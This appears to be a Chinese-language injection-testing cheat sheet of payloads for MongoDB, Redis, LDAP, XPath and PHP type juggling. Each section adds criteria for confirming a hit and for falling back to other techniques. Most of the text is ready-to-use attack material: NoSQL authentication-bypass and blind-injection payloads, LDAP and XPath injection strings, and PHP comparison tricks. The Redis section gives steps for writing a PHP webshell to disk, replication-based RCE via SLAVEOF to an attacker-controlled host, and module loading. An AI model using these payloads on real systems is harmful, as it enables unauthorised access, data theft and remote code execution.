# NoSQL / LDAP / XPath / 类型混淆

## MongoDB

### 认证绕过

```json
{"username": "admin", "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": "^.*"}}
```

GET 形式：`username=admin&password[$ne]=1`。

### 盲注

```json
{"username": "admin", "password": {"$regex": "^a"}}
```

按首字符逐位试；`$where` 可执行 JS（旧版本/未禁用）：

```json
{"$where": "this.password.match(/^a/)"}
{"$where": "sleep(3000) || true"}
```

### 判定

- 登录成功/失败差异稳定，且换操作符改变结果 → 命中
- `$where` 时间差 ≥ 基线+2s，连续两次成立
- 假点：应用把对象转成字符串（`[object Object]`）后查询

## Redis

未授权或 SSRF 可达时：

```text
INFO / CONFIG GET dir / CONFIG SET dir /path / CONFIG SET dbfilename x.php
SET key "<?php ...?>" / SAVE
SLAVEOF HOST PORT           # 主从复制 RCE
MODULE LOAD /path/module.so
```

判定：`INFO` 返回 `redis_version`；写文件后用 HTTP 访问验证。

## LDAP

过滤器注入字符：`* ( ) \ NUL`。

```text
(uid=*)(uid=*))(|(uid=*
admin)(&)
*)(objectClass=*
```

盲注：用 `*` 与精确值比较返回差异；属性枚举 `(attr=*)`。

判定：认证绕过或返回条目数变化；只报错不算。

## XPath

```text
' or '1'='1
'] | //* | a['
x' or name()='username' or 'x'='y
```

盲注按节点名/字符串长度逐位。

## PHP 类型混淆

| 形态 | 绕过 |
| --- | --- |
| `==` 松散比较 | `0e123` == `0e456`；`"0" == 0` |
| 数组 vs 字符串 | `password[]=x` 让 `strcmp` 返回 null |
| JSON `true` | `{"admin": true}` 通过 `== 1` |
| 哈希比较 | `0e` 碰撞（MD5/SHA1 旧值） |

判定：同一请求只改类型（字符串→数组/布尔）后通过。

## 判定与失败分支

- `hit`：认证绕过、数据越界读取、命令/文件副作用，三者之一且可复现
- 假点：只改变报错文案；只影响前端
- 失败：换注入位置（body→query→header）、换编码、换操作符；MongoDB 新版禁用 `$where` 时转 `$regex` 盲注
